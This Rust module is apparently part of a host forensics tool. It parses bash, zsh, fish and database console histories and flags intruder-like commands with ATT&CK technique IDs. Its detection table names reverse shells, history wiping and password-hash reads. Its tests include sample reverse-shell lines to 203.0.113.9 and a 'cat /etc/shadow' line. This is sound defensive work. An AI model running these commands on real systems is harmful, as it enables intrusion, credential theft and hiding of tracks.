// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! The commands people typed, as their shells kept them: bash, zsh, fish, ash, and the consoles of
//! Python, MySQL, PostgreSQL and Redis. Each line is compared with what intruders typically do, and what
//! fits says why, with the technique. A history proves little by its silence: it is written when the
//! shell ends, its owner can edit it, and switching it off takes one word (T1070.003).
//!
//! Passwords given on a command line are left out of what is shown.

use serde::Serialize;

use crate::fsys::Root;
use crate::sys::preload::Level;
use crate::util::sanitize;

/// One command.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Command {
    /// Whose history it is in.
    pub user: String,
    /// The file.
    pub file: String,
    /// The line of the file, from 1.
    pub line: usize,
    /// When it was run, where the shell noted that (seconds since 1970; 0: it didn't).
    pub at: i64,
    /// What was typed, passwords left out.
    pub text: String,
    /// How much it matters.
    pub level: Level,
    /// What it does and the technique, for the ones that matter.
    pub why: String,
}

/// The history files of a home: (name, which shell or console).
const FILES: &[(&str, &str)] = &[
    (".bash_history", "bash"),
    (".zsh_history", "zsh"),
    (".zhistory", "zsh"),
    (".histfile", "zsh"),
    (".local/share/fish/fish_history", "fish"),
    (".ash_history", "ash"),
    (".sh_history", "ksh"),
    (".python_history", "python"),
    (".mysql_history", "mysql"),
    (".mariadb_history", "mysql"),
    (".psql_history", "psql"),
    (".rediscli_history", "redis"),
];

/// What a command does that deserves a look: every part in a line (all of them), how much, and why. The
/// parts are looked for as they stand; a leading space means the start of a word.
const SIGNS: &[(&[&str], Level, &str)] = &[
    // covering tracks
    (&[" history -c"], Level::Alert, "clears the shell history (T1070.003)"),
    (&[" history -d"], Level::Review, "deletes a line of the shell history (T1070.003)"),
    (&[" unset HISTFILE"], Level::Alert, "stops the shell from keeping a history (T1070.003)"),
    (&["HISTFILE=/dev/null"], Level::Alert, "throws the shell history away (T1070.003)"),
    (&["HISTSIZE=0"], Level::Alert, "stops the shell from keeping a history (T1070.003)"),
    (&[" set +o history"], Level::Alert, "stops the shell from keeping a history (T1070.003)"),
    (&[" rm ", "_history"], Level::Alert, "deletes a history file (T1070.003)"),
    (&[" rm ", "/var/log/"], Level::Review, "deletes logs (T1070.002)"),
    (&[" shred ", "/var/log"], Level::Alert, "destroys logs (T1070.002)"),
    (&["> /var/log/"], Level::Review, "empties or overwrites a log (T1070.002)"),
    (&[" truncate ", "/var/log"], Level::Review, "empties a log (T1070.002)"),
    (&[" touch ", " -r "], Level::Review, "gives a file another one's dates (T1070.006)"),
    (&[" touch ", " -t "], Level::Review, "sets a file's date by hand (T1070.006)"),
    (&["journalctl --vacuum"], Level::Info, "shortens the journal (T1070.002)"),
    // turning protections off
    (&["setenforce 0"], Level::Review, "switches SELinux to permissive (T1685)"),
    (&["systemctl", " stop ", "auditd"], Level::Alert, "stops the audit log (T1685.004)"),
    (&["auditctl -e 0"], Level::Alert, "switches auditing off (T1685.004)"),
    (&["auditctl -D"], Level::Alert, "deletes the audit rules (T1685.004)"),
    (&["iptables -F"], Level::Review, "empties the firewall (T1685)"),
    (&["ufw disable"], Level::Review, "switches the firewall off (T1685)"),
    (&["systemctl", "disable", "firewalld"], Level::Review, "switches the firewall off (T1685)"),
    (&[" chattr +i"], Level::Review, "makes a file unchangeable (T1222.002)"),
    (&[" chattr -i"], Level::Review, "makes a protected file changeable (T1222.002)"),
    // staying
    (&["authorized_keys", ">>"], Level::Review, "adds a key that may log in (T1098.004)"),
    (&["/etc/ld.so.preload"], Level::Alert, "touches the file that loads a library into every program (T1574.006)"),
    (&[" chmod ", "4755"], Level::Review, "makes a program run with its owner's rights (T1548.001)"),
    (&[" chmod ", "u+s"], Level::Review, "makes a program run with its owner's rights (T1548.001)"),
    (&[" chmod ", "+s "], Level::Review, "makes a program run with its owner's rights (T1548.001)"),
    (&[" setcap "], Level::Review, "gives a program a part of root's rights (T1548.001)"),
    (&[" useradd "], Level::Review, "makes an account (T1136.001)"),
    (&[" usermod ", "sudo"], Level::Review, "makes somebody an administrator (T1098.007)"),
    (&[" usermod ", "wheel"], Level::Review, "makes somebody an administrator (T1098.007)"),
    (&["NOPASSWD"], Level::Review, "allows commands as root without a password (T1548.003)"),
    (&[" insmod "], Level::Review, "loads a kernel module from a file (T1547.006)"),
    (&["crontab -"], Level::Info, "looks at or changes scheduled jobs (T1053.003)"),
    // credentials
    (&[" cat ", "/etc/shadow"], Level::Alert, "reads the password hashes (T1003.008)"),
    (&[" cp ", "/etc/shadow"], Level::Alert, "copies the password hashes (T1003.008)"),
    (&[" unshadow "], Level::Alert, "prepares password hashes for cracking (T1003.008)"),
    (&["linpeas"], Level::Alert, "runs a search for ways to become root (T1082, T1068)"),
    (&["LinEnum"], Level::Alert, "runs a search for ways to become root (T1082, T1068)"),
    (&["pspy"], Level::Review, "watches other accounts' processes (T1057)"),
    (&["mimipenguin"], Level::Alert, "reads passwords from memory (T1003.007)"),
    (&[" find ", "-perm", "4000"], Level::Review, "looks for programs that run as their owner (T1548.001)"),
    (&[" find ", "id_rsa"], Level::Alert, "looks for private keys (T1552.004)"),
    (&["getcap -r"], Level::Review, "looks for programs with special rights (T1548.001)"),
    (&["169.254.169.254"], Level::Review, "asks the cloud's metadata service, which hands out credentials (T1552.005)"),
    // getting tools, getting out
    (&[" nc ", " -e"], Level::Alert, "gives a shell to a network connection (T1059.004)"),
    (&[" ncat ", " -e"], Level::Alert, "gives a shell to a network connection (T1059.004)"),
    (&[" socat ", "exec:"], Level::Alert, "gives a program to a network connection (T1059.004)"),
    (&[" chisel "], Level::Alert, "tunnels through the network (T1572)"),
    (&[" ngrok "], Level::Review, "makes this machine reachable from outside (T1572)"),
    (&["cloudflared tunnel"], Level::Review, "makes this machine reachable from outside (T1572)"),
    (&[" ssh ", " -R "], Level::Review, "opens a way back through SSH (T1572)"),
    (&[" ssh ", " -D "], Level::Review, "uses SSH as a proxy (T1090)"),
    (&[" nmap "], Level::Review, "scans machines (T1046)"),
    (&[" masscan "], Level::Alert, "scans networks fast (T1046)"),
    (&["xmrig"], Level::Alert, "mines cryptocurrency (T1496.001)"),
    (&["stratum+tcp"], Level::Alert, "mines cryptocurrency (T1496.001)"),
    (&[" rclone ", " copy "], Level::Info, "copies files to a cloud (T1567.002)"),
    (&[" docker ", "-v /:/"], Level::Review, "mounts the whole machine into a container (T1611)"),
    (&["nsenter", "-t 1"], Level::Review, "leaves a container for the machine (T1611)"),
    // destroying
    (&[" dd ", "of=/dev/sd"], Level::Review, "overwrites a disk (T1561)"),
    (&[" wipefs ", "-a"], Level::Review, "removes a disk's signatures (T1561.002)"),
];

/// What a command line shows, the most telling sign of all.
pub fn judge(line: &str) -> (Level, String) {
    // a space in front, so that " rm " also finds the first word, and after each separator
    let l = format!(" {} ", line.replace([';', '|', '&', '(', '\t'], " ; ").replace("  ", " "));
    let own = SIGNS.iter().filter(|(parts, ..)| parts.iter().all(|p| l.contains(p))).map(|(_, lv, w)| (*lv, w.to_string()));
    let script = crate::security::script::judge(line, true).into_iter().map(|s| (if s.sure { Level::Alert } else { Level::Review }, format!("{} (T1059.004)", s.what)));
    own.chain(script).min_by_key(|(l, _)| *l).unwrap_or((Level::Info, String::new()))
}

/// The commands of one file's text: (line, time, command). bash writes "#1700000000" over a command when
/// HISTTIMEFORMAT is set; zsh ": 1700000000:0;command", a line ending in \ going on; fish "- cmd: x" and
/// "  when: 1700000000".
pub fn parse(kind: &str, text: &str) -> Vec<(usize, i64, String)> {
    let mut out: Vec<(usize, i64, String)> = Vec::new();
    let mut at = 0;
    let mut more = false;
    for (i, l) in text.lines().enumerate() {
        match kind {
            "fish" => {
                if let Some(c) = l.strip_prefix("- cmd: ") {
                    out.push((i + 1, 0, c.replace("\\n", " ; ")));
                } else if let Some(w) = l.trim().strip_prefix("when: ")
                    && let Some(e) = out.last_mut()
                {
                    e.1 = w.trim().parse().unwrap_or(0);
                }
            }
            "zsh" => {
                let end = l.ends_with('\\');
                let body = l.trim_end_matches('\\');
                if more && let Some(e) = out.last_mut() {
                    e.2.push_str(" ; ");
                    e.2.push_str(body);
                } else if let Some((t, c)) = l.strip_prefix(": ").and_then(|r| r.split_once(';')) {
                    out.push((i + 1, t.split(':').next().and_then(|t| t.trim().parse().ok()).unwrap_or(0), c.trim_end_matches('\\').to_string()));
                } else {
                    out.push((i + 1, 0, body.to_string()));
                }
                more = end;
            }
            _ => {
                if let Some(t) = l.strip_prefix('#').and_then(|t| t.parse::<i64>().ok()).filter(|t| *t > 100_000_000) {
                    at = t;
                } else if kind == "mysql" && l == "_HiStOrY_V2_" {
                    // libedit's first line; its spaces are written \040
                } else if !l.trim().is_empty() {
                    out.push((i + 1, at, if kind == "mysql" { l.replace("\\040", " ") } else { l.to_string() }));
                    at = 0;
                }
            }
        }
    }
    out
}

/// Every history of every home, and what stands out about the files themselves (missing, emptied, linked
/// away): (commands, notes).
pub fn collect(root: &Root) -> (Vec<Command>, Vec<(String, Level, String)>) {
    let mut out = Vec::new();
    let mut notes = Vec::new();
    let accounts = crate::sys::users::parse_passwd(&root.read_string("/etc/passwd").unwrap_or_default());
    for home in crate::sys::preload::homes(root) {
        let user = accounts.iter().find(|a| a.4 == home).map(|a| a.0.clone()).unwrap_or_else(|| home.rsplit('/').next().unwrap_or("").to_string());
        for (f, kind) in FILES {
            let p = format!("{}/{f}", home.trim_end_matches('/'));
            let Ok(m) = std::fs::symlink_metadata(root.p(&p)) else { continue };
            if m.file_type().is_symlink() {
                let to = std::fs::read_link(root.p(&p)).map(|t| t.to_string_lossy().into_owned()).unwrap_or_default();
                notes.push((p, if to.starts_with("/dev/") { Level::Alert } else { Level::Review }, format!("the history is a link to {}: {}", sanitize(&to), if to.starts_with("/dev/") { "what is typed is thrown away (T1070.003)" } else { "it is kept somewhere else" })));
                continue;
            }
            if m.is_file() && m.len() == 0 {
                notes.push((p, Level::Review, "the history is empty: a new account, or it was cleared (T1070.003)".into()));
                continue;
            }
            let Some(t) = root.read_start(&p) else {
                notes.push((p, Level::Info, "can't be read".into()));
                continue;
            };
            for (line, at, c) in parse(kind, &t) {
                // SQL and Python are other languages: only a shell's commands are judged
                let shell = matches!(*kind, "bash" | "zsh" | "fish" | "ash" | "ksh");
                let (level, why) = if shell { judge(&c) } else { (Level::Info, String::new()) };
                let text = if matches!(*kind, "mysql" | "psql" | "redis") { sql_without_secrets(&c) } else { crate::report::process::line_without_secrets(&sanitize(&c)) };
                out.push(Command { user: user.clone(), file: p.clone(), line, at, text, level, why });
            }
        }
    }
    (out, notes)
}

/// A database console's line without the passwords such lines hold: IDENTIFIED BY 'x', PASSWORD 'x', AUTH x.
fn sql_without_secrets(l: &str) -> String {
    let l = sanitize(l);
    let up = l.to_ascii_uppercase();
    for k in ["IDENTIFIED BY", "PASSWORD", "AUTH ", "REQUIREPASS", "MASTERAUTH"] {
        if let Some(i) = up.find(k) {
            // upper-casing ASCII keeps every byte in its place
            return format!("{} (left out)", &l[..i + k.len()].trim_end());
        }
    }
    l
}

/// The events of the commands whose time is known, for the time line.
pub fn events(cmds: &[Command], from: i64, to: i64) -> Vec<super::timeline::Event> {
    use super::timeline::{Event, Source};
    cmds.iter().filter(|c| c.at >= from && c.at <= to && c.at > 0).map(|c| Event::new(c.at, Source::Command, &c.user, format!("typed: {}", crate::util::ellipsize(&c.text, 240)), &c.file).flag(c.level, &c.why)).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn histories_as_each_shell_writes_them() {
        assert_eq!(parse("bash", "ls\n#1700000000\ncd /tmp\n\nid\n"), [(1, 0, "ls".to_string()), (3, 1_700_000_000, "cd /tmp".into()), (5, 0, "id".into())]);
        assert_eq!(parse("bash", "# a comment\n#12\n").len(), 2, "only a time is a time");
        assert_eq!(parse("zsh", ": 1700000000:5;echo a\\\nb\nls\n"), [(1, 1_700_000_000, "echo a ; b".to_string()), (3, 0, "ls".into())]);
        assert_eq!(parse("fish", "- cmd: git log\n  when: 1700000000\n  paths:\n    - x\n- cmd: ls\n"), [(1, 1_700_000_000, "git log".to_string()), (5, 0, "ls".into())]);
        assert_eq!(parse("mysql", "_HiStOrY_V2_\nshow\\040tables;\n"), [(2, 0, "show tables;".to_string())]);
        for k in ["bash", "zsh", "fish", "mysql"] {
            for t in ["", "\\", ": ", ": ;", "#", "- cmd: ", "  when: x", "\n\n"] {
                parse(k, t);
            }
        }
    }

    #[test]
    fn what_intruders_type_and_what_everybody_types() {
        for (c, l, t) in [
            ("history -c", Level::Alert, "T1070.003"),
            ("cd /tmp; rm -rf ~/.bash_history", Level::Alert, "T1070.003"),
            ("cat /etc/shadow", Level::Alert, "T1003.008"),
            ("nc 203.0.113.9 4444 -e /bin/sh", Level::Alert, "T1059.004"),
            ("find / -perm -4000 -type f 2>/dev/null", Level::Review, "T1548.001"),
            ("echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys", Level::Review, "T1098.004"),
            ("bash -i >& /dev/tcp/203.0.113.9/443 0>&1", Level::Alert, "T1059.004"),
            ("touch -r /bin/ls /usr/bin/x", Level::Review, "T1070.006"),
        ] {
            let (lv, why) = judge(c);
            assert!(lv == l && why.contains(t), "{c}: {lv:?} {why}");
        }
        for c in ["ls -la", "vim /etc/nginx/nginx.conf", "sudo apt update", "git commit -m 'remove history -x'", "systemctl restart nginx", "cat /etc/passwd", "grep -r password /var/log/syslog", "touch newfile", "firm -x", "ssh -p 22 host", "docker run -v /srv:/data img"] {
            assert_eq!(judge(c), (Level::Info, String::new()), "{c}");
        }
    }

    #[test]
    fn a_home_s_histories() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-history-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        for d in ["/etc", "/root", "/home/al/.local/share/fish"] {
            std::fs::create_dir_all(root.p(d)).unwrap();
        }
        std::fs::write(root.p("/etc/passwd"), "root:x:0:0:root:/root:/bin/bash\nal:x:1000:1000::/home/al:/bin/bash\n").unwrap();
        std::fs::write(root.p("/root/.bash_history"), "mysql -uroot -phunter2\nid\n").unwrap();
        std::os::unix::fs::symlink("/dev/null", root.p("/home/al/.bash_history")).unwrap();
        std::fs::write(root.p("/home/al/.mysql_history"), "CREATE USER x IDENTIFIED BY 'geheim';\n").unwrap();
        std::fs::write(root.p("/home/al/.zsh_history"), "").unwrap();
        let (c, n) = collect(&root);
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(c.len(), 3);
        assert!(!format!("{c:?}").contains("hunter2") && !format!("{c:?}").contains("geheim"), "{c:?}");
        assert!(n.iter().any(|(p, l, _)| p == "/home/al/.bash_history" && *l == Level::Alert) && n.iter().any(|(p, ..)| p.ends_with(".zsh_history")), "{n:?}");
        assert_eq!(c.iter().filter(|c| c.user == "al").count(), 1);
    }
}
